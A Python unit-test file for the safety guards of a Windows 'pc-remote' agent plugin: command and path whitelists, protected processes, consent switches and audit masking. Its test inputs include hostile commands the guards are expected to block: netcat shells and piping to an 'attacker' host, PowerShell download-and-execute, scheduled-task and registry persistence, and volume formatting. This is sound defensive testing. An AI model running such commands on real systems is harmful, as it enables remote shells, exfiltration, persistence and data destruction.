"""pc-remote 的单元测试。

**重点不是功能，是笼子。** 七块：

1. 命令白名单 —— 每段都要过、危险语法、路径前缀、大小写
2. 危险语法 —— `$()` / 反引号 / 重定向 / 下载 / 持久化 / 破坏性
3. 路径白名单 —— 根目录、`..` 穿越、NUL、大小写、空配置默认拒
4. 进程保护 —— 关键进程名、pid ≤ 4、别名路径
5. 三层闸 —— 总闸、明示同意、合成状态
6. 审计 —— 记录、脱敏、保留上限、只看被拒
7. 工具层 —— **默认关闭时一律拒**、假 Agent 端到端、超时夹取

**没有任何一条用例发真实 HTTP**：`PcAgentClient` 一律注入假实现。
"""

from __future__ import annotations

import sys
import tempfile
import unittest
from pathlib import Path
from typing import Any, Mapping

HERE = Path(__file__).resolve().parent
HOST_DIR = HERE.parent.parent
for candidate in (str(HOST_DIR), str(HERE)):
    if candidate not in sys.path:
        sys.path.insert(0, candidate)

import platform_api  # noqa: E402
import plugin_test_support as sup  # noqa: E402

pc = sup.load_plugin_module(HERE, alias="pc_remote")


class FakeAgent:
    """假的 Agent 客户端：记下每次调用，按配置返回。"""

    def __init__(self, *, ok: bool = True, data: Mapping[str, Any] | None = None, error: str = "") -> None:
        self.ok = ok
        self.data = dict(data or {})
        self.error = error
        self.calls: list[dict[str, Any]] = []

    def call(
        self,
        method: str,
        url: str,
        token: str,
        *,
        path: str = "",
        payload: Mapping[str, Any] | None = None,
        timeout: float | None = None,
    ) -> dict[str, Any]:
        self.calls.append(
            {"method": method, "url": url, "token": token, "path": path, "payload": dict(payload or {})}
        )
        if not self.ok:
            return {"ok": False, "status": 0, "data": {}, "error": self.error}
        return {"ok": True, "status": 200, "data": dict(self.data), "error": ""}


def make_plugin(*, enabled: bool = True, consent: bool = True, client: Any = None, **over: Any):
    config = {
        "enable_pc_remote": enabled,
        "explicit_consent": consent,
        "agent_url": "http://127.0.0.1:8765",
        "token": "test-token-1234567890",
        "allowed_programs": list(pc.DEFAULT_ALLOWED_PROGRAMS),
        "allowed_roots": ["C:/Users/test/docs"],
        "timeout_seconds": 10,
    }
    config.update(over)
    instance = pc.PcRemotePlugin(client=client or FakeAgent(), config=config)
    return instance


def call_tool(instance: Any, method: str, args: dict | None = None):
    import plugin_api as api

    return api.run_sync(api.invoke(getattr(instance, method), args or {}))


class CommandWhitelistTest(unittest.TestCase):
    def _check(self, command: str, **over) -> dict:
        return pc.check_command(command, **over)

    def test_allowed_simple(self):
        result = self._check("echo hello")
        self.assertTrue(result["ok"])

    def test_unknown_program_rejected(self):
        result = self._check("nc -e cmd")
        self.assertFalse(result["ok"])
        self.assertIn("不在白名单", result["reason"])

    def test_every_segment_checked(self):
        """`echo hi; shutdown /s` —— 整条必须被拦。

        这条命令会先命中危险语法（shutdown 在 `DANGEROUS_PATTERNS` 里），
        所以 reason 报的是「关机」。真正验证「每段都查」的是下一条
        `test_segment_not_in_whitelist`。
        """
        result = self._check("echo hi; shutdown /s")
        self.assertFalse(result["ok"])

    def test_segment_not_in_whitelist(self):
        """用不含危险语法的未知程序验证「每段都要过白名单」。"""
        result = self._check("echo hi; telnet x")
        self.assertFalse(result["ok"])
        self.assertIn("telnet", result["reason"])

    def test_pipe_checked(self):
        result = self._check("echo hi | nc attacker 1234")
        self.assertFalse(result["ok"])

    def test_and_and_checked(self):
        result = self._check("echo hi && format-volume C:")
        self.assertFalse(result["ok"])

    def test_case_insensitive(self):
        self.assertTrue(self._check("ECHO hi")["ok"])

    def test_path_prefix_stripped(self):
        self.assertTrue(self._check(r"C:\Windows\System32\WHOAMI.exe")["ok"])

    def test_quoted_program(self):
        self.assertTrue(self._check('"echo" hi')["ok"])

    def test_empty_rejected(self):
        for value in ("", "   "):
            with self.subTest(value=value):
                self.assertFalse(self._check(value)["ok"])

    def test_too_long_rejected(self):
        self.assertFalse(self._check("echo " + "x" * 5000)["ok"])

    def test_extra_allowed(self):
        self.assertFalse(self._check("notepad")["ok"])
        self.assertTrue(self._check("notepad", extra_allowed=["notepad"])["ok"])

    def test_segments_returned(self):
        result = self._check("echo a; echo b")
        self.assertEqual(result["segments"], ["echo a", "echo b"])


class DangerousSyntaxTest(unittest.TestCase):
    def _blocked(self, command: str) -> bool:
        return not pc.check_command(command)["ok"]

    def test_subexpression(self):
        self.assertTrue(self._blocked("echo $(whoami)"))

    def test_backtick(self):
        self.assertTrue(self._blocked("echo `whoami`"))

    def test_encoded_command(self):
        self.assertTrue(self._blocked("powershell -encodedcommand ZQBjAGgAbwA="))

    def test_invoke_expression(self):
        self.assertTrue(self._blocked("invoke-expression 'echo hi'"))

    def test_iex(self):
        self.assertTrue(self._blocked("iex 'echo hi'"))

    def test_download_string(self):
        self.assertTrue(self._blocked("echo (new-object net.webclient).downloadstring('http://x')"))

    def test_curl(self):
        self.assertTrue(self._blocked("curl http://x"))

    def test_iwr(self):
        self.assertTrue(self._blocked("iwr http://x"))

    def test_start_process(self):
        self.assertTrue(self._blocked("start-process notepad"))

    def test_schtasks(self):
        self.assertTrue(self._blocked("schtasks /create /tn x"))

    def test_reg_add(self):
        self.assertTrue(self._blocked("reg add HKCU\\x"))

    def test_new_service(self):
        self.assertTrue(self._blocked("new-service -name x"))

    def test_set_executionpolicy(self):
        self.assertTrue(self._blocked("set-executionpolicy unrestricted"))

    def test_add_type(self):
        self.assertTrue(self._blocked("add-type -typedefinition 'x'"))

    def test_redirect(self):
        self.assertTrue(self._blocked("echo hi > c:/x.txt"))

    def test_remove_item(self):
        self.assertTrue(self._blocked("remove-item c:/x"))

    def test_format_volume(self):
        self.assertTrue(self._blocked("format-volume c:"))

    def test_shutdown(self):
        self.assertTrue(self._blocked("shutdown /s"))

    def test_restart(self):
        self.assertTrue(self._blocked("restart-computer"))

    def test_clean_command_passes(self):
        self.assertTrue(pc.check_command("get-process | select-object -first 5")["ok"])

    def test_hits_reported(self):
        hits = pc.find_dangerous("echo $(x)")
        self.assertTrue(hits)
        self.assertIn("reason", hits[0])


class PathWhitelistTest(unittest.TestCase):
    def test_inside_root(self):
        result = pc.check_path("C:/Users/test/docs/a.txt", allowed_roots=["C:/Users/test/docs"])
        self.assertTrue(result["ok"])

    def test_exact_root(self):
        result = pc.check_path("C:/Users/test/docs", allowed_roots=["C:/Users/test/docs"])
        self.assertTrue(result["ok"])

    def test_outside_root(self):
        result = pc.check_path("C:/Windows/System32/cmd.exe", allowed_roots=["C:/Users/test/docs"])
        self.assertFalse(result["ok"])

    def test_prefix_lookalike_rejected(self):
        """`docs-evil` 不能因为前缀像 `docs` 就通过。"""
        result = pc.check_path("C:/Users/test/docs-evil/a.txt", allowed_roots=["C:/Users/test/docs"])
        self.assertFalse(result["ok"])

    def test_traversal_rejected(self):
        result = pc.check_path("C:/Users/test/docs/../../../Windows/a.txt", allowed_roots=["C:/Users/test/docs"])
        self.assertFalse(result["ok"])
        self.assertIn("..", result["reason"])

    def test_backslash_normalized(self):
        result = pc.check_path(r"C:\Users\test\docs\a.txt", allowed_roots=["C:/Users/test/docs"])
        self.assertTrue(result["ok"])

    def test_case_insensitive(self):
        result = pc.check_path("c:/users/TEST/DOCS/a.txt", allowed_roots=["C:/Users/test/docs"])
        self.assertTrue(result["ok"])

    def test_no_roots_denies_by_default(self):
        """空白名单 = 默认拒绝，不是默认全通。"""
        result = pc.check_path("C:/any/a.txt", allowed_roots=[])
        self.assertFalse(result["ok"])
        self.assertIn("默认拒绝", result["reason"])

    def test_allow_any_still_blocks_traversal(self):
        result = pc.check_path("C:/a/../b", allowed_roots=[], allow_any=True)
        self.assertFalse(result["ok"])

    def test_allow_any_allows_other(self):
        self.assertTrue(pc.check_path("C:/any/a.txt", allow_any=True)["ok"])

    def test_empty_path(self):
        self.assertFalse(pc.check_path("")["ok"])

    def test_nul_byte(self):
        self.assertFalse(pc.check_path("C:/a\x00b")["ok"])


class ProcessGuardTest(unittest.TestCase):
    def _check(self, name: str = "", pid: Any = None) -> dict:
        return pc.check_process(name, pid)

    def test_normal_process(self):
        result = self._check("notepad.exe")
        self.assertTrue(result["ok"])
        self.assertEqual(result["mode"], "name")

    def test_protected_rejected(self):
        for name in ("lsass.exe", "csrss.exe", "svchost.exe", "winlogon.exe"):
            with self.subTest(name=name):
                result = self._check(name)
                self.assertFalse(result["ok"])
                self.assertIn("系统关键进程", result["reason"])

    def test_protected_with_path(self):
        result = self._check(r"C:\Windows\System32\lsass.exe")
        self.assertFalse(result["ok"])

    def test_protected_case_insensitive(self):
        self.assertFalse(self._check("LSASS.EXE")["ok"])

    def test_pid_normal(self):
        result = self._check(pid=1234)
        self.assertTrue(result["ok"])
        self.assertEqual(result["mode"], "pid")

    def test_low_pid_rejected(self):
        for pid in (0, 1, 4):
            with self.subTest(pid=pid):
                self.assertFalse(self._check(pid=pid)["ok"])

    def test_pid_5_allowed(self):
        self.assertTrue(self._check(pid=5)["ok"])

    def test_bad_pid(self):
        self.assertFalse(self._check(pid="abc")["ok"])

    def test_nothing_given(self):
        result = self._check()
        self.assertFalse(result["ok"])
        self.assertIn("需要 pid 或 name", result["reason"])


class GateTest(unittest.TestCase):
    def test_disabled(self):
        gate = pc.check_enabled(enabled=False, consent=True)
        self.assertFalse(gate["ok"])
        self.assertEqual(gate["stage"], "disabled")
        self.assertIn("enable_pc_remote", gate["reason"])

    def test_no_consent(self):
        gate = pc.check_enabled(enabled=True, consent=False)
        self.assertFalse(gate["ok"])
        self.assertEqual(gate["stage"], "no_consent")
        self.assertIn("explicit_consent", gate["reason"])

    def test_both_off(self):
        gate = pc.check_enabled(enabled=False, consent=False)
        self.assertEqual(gate["stage"], "disabled")

    def test_both_on(self):
        gate = pc.check_enabled(enabled=True, consent=True)
        self.assertTrue(gate["ok"])
        self.assertEqual(gate["stage"], "enabled")


class AuditTest(unittest.TestCase):
    def setUp(self) -> None:
        self.now = {"t": 1000.0}
        self.audit = pc.AuditLog(keep=3, clock=lambda: self.now["t"])

    def test_record(self):
        entry = self.audit.record("pc_exec", ok=True, detail="ok", params={"command": "echo"})
        self.assertTrue(entry.ok)
        self.assertEqual(len(self.audit.entries), 1)

    def test_keep_limit(self):
        for index in range(5):
            self.audit.record("t", ok=True, detail=str(index))
        self.assertEqual(len(self.audit.entries), 3)
        self.assertEqual(self.audit.entries[-1].detail, "4")

    def test_denied(self):
        self.audit.record("a", ok=True)
        self.audit.record("b", ok=False, detail="nope")
        denied = self.audit.denied()
        self.assertEqual(len(denied), 1)
        self.assertEqual(denied[0]["tool"], "b")

    def test_recent(self):
        for index in range(5):
            self.audit.record("t", ok=True, detail=str(index))
        self.assertEqual(len(self.audit.recent(2)), 2)

    def test_clear(self):
        self.audit.record("a", ok=True)
        self.audit.clear()
        self.assertEqual(self.audit.entries, [])

    def test_persist(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "nested" / "audit.jsonl"
            audit = pc.AuditLog(path=path)
            audit.record("pc_exec", ok=True, detail="ok")
            self.assertTrue(path.is_file())
            self.assertIn("pc_exec", path.read_text(encoding="utf-8"))

    def test_token_masked(self):
        summary = pc.summarize_params({"token": "secret", "command": "echo"})
        self.assertEqual(summary["token"], "***")
        self.assertEqual(summary["command"], "echo")

    def test_long_string_truncated(self):
        summary = pc.summarize_params({"command": "x" * 500})
        self.assertIn("共 500 字符", summary["command"])

    def test_content_masked(self):
        summary = pc.summarize_params({"content": "x" * 500})
        self.assertEqual(summary["content"], "<500 字符>")


class HelperTest(unittest.TestCase):
    def test_split_command(self):
        self.assertEqual(pc.split_command("echo a; echo b"), ["echo a", "echo b"])
        self.assertEqual(pc.split_command("a && b"), ["a", "b"])
        self.assertEqual(pc.split_command("a || b"), ["a", "b"])
        self.assertEqual(pc.split_command("a | b"), ["a", "b"])

    def test_split_empty(self):
        self.assertEqual(pc.split_command(""), [])
        self.assertEqual(pc.split_command(" ; ; "), [])

    def test_first_token(self):
        self.assertEqual(pc.first_token("echo hi"), "echo")
        self.assertEqual(pc.first_token(r"C:\x\WHOAMI.exe /all"), "whoami")
        self.assertEqual(pc.first_token("'echo' hi"), "echo")
        self.assertEqual(pc.first_token(""), "")

    def test_mask_token(self):
        self.assertEqual(pc.mask_token(""), "(空)")
        self.assertEqual(pc.mask_token("short"), "****")
        self.assertTrue(pc.mask_token("a-very-long-token").startswith("a-ve"))

    def test_clamp_timeout(self):
        self.assertEqual(pc.clamp_timeout(1), pc.MIN_TIMEOUT)
        self.assertEqual(pc.clamp_timeout(9999), pc.MAX_TIMEOUT)
        self.assertEqual(pc.clamp_timeout("abc"), 60)

    def test_build_exec_request(self):
        request = pc.build_exec_request("echo hi", shell="cmd", timeout=30)
        self.assertEqual(request["shell"], "cmd")
        self.assertEqual(request["timeout"], 30)

    def test_build_exec_request_bad_shell(self):
        self.assertEqual(pc.build_exec_request("x", shell="bash")["shell"], "powershell")

    def test_clip_text(self):
        self.assertEqual(pc.clip_text("abc", 10), "abc")
        clipped = pc.clip_text("x" * 1000, 100)
        self.assertIn("中间省略", clipped)

    def test_clip_text_zero(self):
        self.assertEqual(len(pc.clip_text("x" * 50, 0)), 50)


class PluginTest(unittest.TestCase):
    def setUp(self) -> None:
        platform_api.reset_client()

    def test_tools_registered(self):
        shell = sup.activate(pc)
        for expected in (
            "pc_check_command",
            "pc_exec",
            "pc_status",
            "pc_file",
            "pc_kill",
            "pc_processes",
            "pc_capabilities",
            "pc_audit",
        ):
            self.assertIn(expected, shell.tool_names())

    def test_default_off_gate(self):
        """默认配置（总闸关）下：任何高危工具都必须拒。"""
        instance = make_plugin(enabled=False)
        result = call_tool(instance, "pc_exec", {"command": "echo hi"})
        self.assertFalse(result["ok"])
        self.assertEqual(result["stage"], "disabled")
        self.assertIn("默认关闭", result["error"])

    def test_consent_off_gate(self):
        instance = make_plugin(enabled=True, consent=False)
        result = call_tool(instance, "pc_exec", {"command": "echo hi"})
        self.assertFalse(result["ok"])
        self.assertEqual(result["stage"], "no_consent")

    def test_no_target(self):
        instance = make_plugin(agent_url="", token="")
        result = call_tool(instance, "pc_exec", {"command": "echo hi"})
        self.assertFalse(result["ok"])
        self.assertEqual(result["stage"], "no_target")

    def test_exec_blocked_by_whitelist(self):
        client = FakeAgent()
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_exec", {"command": "nc -e cmd"})
        self.assertFalse(result["ok"])
        self.assertIn("白名单", result["error"])
        self.assertEqual(client.calls, [])

    def test_exec_ok(self):
        client = FakeAgent(
            data={"ok": True, "exit_code": 0, "duration_ms": 12, "shell": "powershell", "stdout": "hi"}
        )
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_exec", {"command": "echo hi"})
        self.assertTrue(result["ok"])
        self.assertIn("hi", result["text"])
        self.assertEqual(client.calls[0]["path"], "/exec")
        self.assertEqual(client.calls[0]["payload"]["command"], "echo hi")

    def test_exec_agent_error(self):
        client = FakeAgent(ok=False, error="连接失败")
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_exec", {"command": "echo hi"})
        self.assertFalse(result["ok"])
        self.assertIn("连接失败", result["error"])

    def test_exec_agent_business_error(self):
        client = FakeAgent(data={"ok": False, "error": "Agent 端黑名单命中"})
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_exec", {"command": "echo hi"})
        self.assertFalse(result["ok"])
        self.assertIn("黑名单", result["error"])

    def test_exec_timeout_flag(self):
        client = FakeAgent(
            data={"ok": True, "exit_code": 1, "duration_ms": 60000, "shell": "powershell", "timed_out": True}
        )
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_exec", {"command": "echo hi"})
        self.assertIn("超时", result["text"])

    def test_status_ok(self):
        client = FakeAgent(
            data={
                "ok": True,
                "host": "PC",
                "user": "me",
                "cpu_percent": 12,
                "memory": {"used_gb": 4, "total_gb": 16, "percent": 25},
                "disks": [{"drive": "C:", "free_gb": 100, "total_gb": 500}],
                "uptime_hours": 3,
            }
        )
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_status", {})
        self.assertTrue(result["ok"])
        self.assertIn("PC", result["text"])
        self.assertIn("C:", result["text"])

    def test_file_path_blocked(self):
        client = FakeAgent()
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_file", {"op": "read", "path": "C:/Windows/win.ini"})
        self.assertFalse(result["ok"])
        self.assertEqual(client.calls, [])

    def test_file_traversal_blocked(self):
        client = FakeAgent()
        instance = make_plugin(client=client)
        result = call_tool(
            instance, "pc_file", {"op": "read", "path": "C:/Users/test/docs/../../Windows/x"}
        )
        self.assertFalse(result["ok"])

    def test_file_write_requires_content(self):
        instance = make_plugin()
        result = call_tool(
            instance, "pc_file", {"op": "write", "path": "C:/Users/test/docs/a.txt"}
        )
        self.assertFalse(result["ok"])
        self.assertIn("content", result["error"])

    def test_file_write_ok(self):
        client = FakeAgent(data={"ok": True, "path": "a.txt", "size": 4})
        instance = make_plugin(client=client)
        result = call_tool(
            instance,
            "pc_file",
            {"op": "write", "path": "C:/Users/test/docs/a.txt", "content": "text"},
        )
        self.assertTrue(result["ok"])
        import base64

        self.assertEqual(
            base64.b64decode(client.calls[0]["payload"]["content_b64"]).decode("utf-8"), "text"
        )

    def test_file_bad_op(self):
        instance = make_plugin()
        result = call_tool(
            instance, "pc_file", {"op": "delete", "path": "C:/Users/test/docs/a.txt"}
        )
        self.assertFalse(result["ok"])

    def test_kill_protected(self):
        client = FakeAgent()
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_kill", {"name": "lsass.exe"})
        self.assertFalse(result["ok"])
        self.assertEqual(client.calls, [])

    def test_kill_normal(self):
        client = FakeAgent(data={"ok": True, "message": "已结束 notepad.exe"})
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_kill", {"name": "notepad.exe"})
        self.assertTrue(result["ok"])
        self.assertEqual(client.calls[0]["payload"], {"name": "notepad.exe"})

    def test_kill_requires_target(self):
        instance = make_plugin()
        self.assertFalse(call_tool(instance, "pc_kill", {})["ok"])

    def test_processes_ok(self):
        client = FakeAgent(data={"ok": True, "processes": [], "total": 0})
        instance = make_plugin(client=client)
        result = call_tool(instance, "pc_processes", {"filter": "note"})
        self.assertTrue(result["ok"])
        self.assertEqual(client.calls[0]["payload"]["filter"], "note")

    def test_check_command_tool_needs_no_gate(self):
        """检查工具不执行任何东西，所以不需要开总闸。"""
        instance = make_plugin(enabled=False)
        result = call_tool(instance, "pc_check_command", {"command": "echo hi"})
        self.assertTrue(result["ok"])

    def test_capabilities(self):
        instance = make_plugin()
        result = call_tool(instance, "pc_capabilities", {})
        self.assertTrue(result["enabled"])
        self.assertTrue(result["explicit_consent"])
        self.assertEqual(result["gate_stage"], "enabled")
        self.assertIn("lsass.exe", result["protected_processes"])
        self.assertGreater(result["dangerous_pattern_count"], 20)

    def test_audit_records_denials(self):
        instance = make_plugin(enabled=False)
        call_tool(instance, "pc_exec", {"command": "echo hi"})
        result = call_tool(instance, "pc_audit", {"denied_only": True})
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["entries"][0]["tool"], "pc_exec")

    def test_audit_masks_token(self):
        instance = make_plugin()
        call_tool(instance, "pc_check_command", {"command": "echo hi", "token": "secret"})
        entries = call_tool(instance, "pc_audit", {"count": 5})["entries"]
        self.assertEqual(entries[-1]["params"]["token"], "***")

    def test_no_real_http(self):
        """本文件一条用例都不该发真实 HTTP —— 客户端全是 FakeAgent。"""
        instance = make_plugin()
        self.assertIsInstance(instance.client, FakeAgent)


class ManifestTest(unittest.TestCase):
    def test_manifest_defaults_off(self):
        """最关键的一条：配置文件里的两个开关**必须都是 false**。"""
        import tomllib

        data = tomllib.loads((HERE / "plugin.toml").read_text("utf-8"))
        self.assertFalse(data["config"]["enable_pc_remote"])
        self.assertFalse(data["config"]["explicit_consent"])
        self.assertEqual(data["status"], "partial")

    def test_manifest_roots_empty(self):
        import tomllib

        data = tomllib.loads((HERE / "plugin.toml").read_text("utf-8"))
        self.assertEqual(data["config"]["allowed_roots"], [])
        self.assertFalse(data["config"]["allow_any_path"])

    def test_manifest_requires_no_platform_action(self):
        import tomllib

        data = tomllib.loads((HERE / "plugin.toml").read_text("utf-8"))
        self.assertEqual(tuple(data["requires_actions"]), pc.REQUIRED_ACTIONS)


if __name__ == "__main__":
    unittest.main()
